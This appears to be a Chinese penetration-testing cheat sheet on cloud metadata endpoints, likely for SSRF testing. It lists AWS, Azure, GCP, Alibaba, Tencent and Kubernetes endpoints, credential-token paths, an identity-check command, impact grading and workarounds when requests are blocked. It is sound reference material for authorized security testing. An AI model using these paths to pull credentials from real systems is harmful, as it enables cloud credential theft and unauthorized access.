# 云元数据

## 端点速查

| 云 | 端点 | 必要 Header / 方法 |
| --- | --- | --- |
| AWS IMDSv1 | `http://169.254.169.254/latest/meta-data/` | 无 |
| AWS IMDSv2 | `PUT http://169.254.169.254/latest/api/token` | `X-aws-ec2-metadata-token-ttl-seconds: 21600`，后续 GET 带 token |
| Azure | `http://169.254.169.254/metadata/instance?api-version=2021-02-01` | `Metadata: true` |
| GCP | `http://metadata.google.internal/computeMetadata/v1/` | `Metadata-Flavor: Google` |
| 阿里云 | `http://100.100.100.200/latest/meta-data/` | 无 |
| 腾讯云 | `http://metadata.tencentyun.com/latest/meta-data/` | 无 |
| K8s Pod | `file:///var/run/secrets/kubernetes.io/serviceaccount/token` | 文件协议 |

## 凭据路径

```text
AWS:    latest/meta-data/iam/security-credentials/<role>
Azure:  metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/
GCP:    computeMetadata/v1/instance/service-accounts/default/token
阿里云: latest/meta-data/ram/security-credentials/<role>
腾讯云: latest/meta-data/cam/security-credentials/<role>
```

拿到临时凭据后先确认身份，再枚举权限，不直接动资源：

```bash
# AWS
AWS_ACCESS_KEY_ID=... AWS_SECRET_ACCESS_KEY=... AWS_SESSION_TOKEN=... aws sts get-caller-identity
# 阿里云 / 腾讯云同理，用对应 CLI 的 sts get-caller-identity
```

## 影响分级

| 拿到 | 影响 |
| --- | --- |
| 实例元数据（主机名/网卡/用户数据） | 资产与初始化脚本，可能含口令 |
| IAM/CAM 临时凭据 | 云控制面读权限起步，按策略可能写 |
| K8s SA token | 集群内 API 权限，按 RBAC 可能横向 |
| 用户数据（user-data） | 启动脚本里的密钥、引导 token |

## 判定

- `Observed`：端点返回 JSON/文本且字段可解释
- `Inferred`：只有回连没有内容 → 只能说明出网，不写"拿到凭据"
- 凭据有效：`get-caller-identity` 返回账号与 ARN/UID

## 失败分支

| 现象 | 下一步 |
| --- | --- |
| 403 / 401 | IMDSv2 或加平台 Header；确认请求方法 |
| 连接超时 | 更改目标端口/路径；某些容器网络屏蔽 169.254 |
| 返回 HTML | 被前置代理接管，试 `100.100.100.200` 等平台地址 |
| 有凭据但无权限 | 转 IAM/CAM 权限枚举，记录只读边界 |
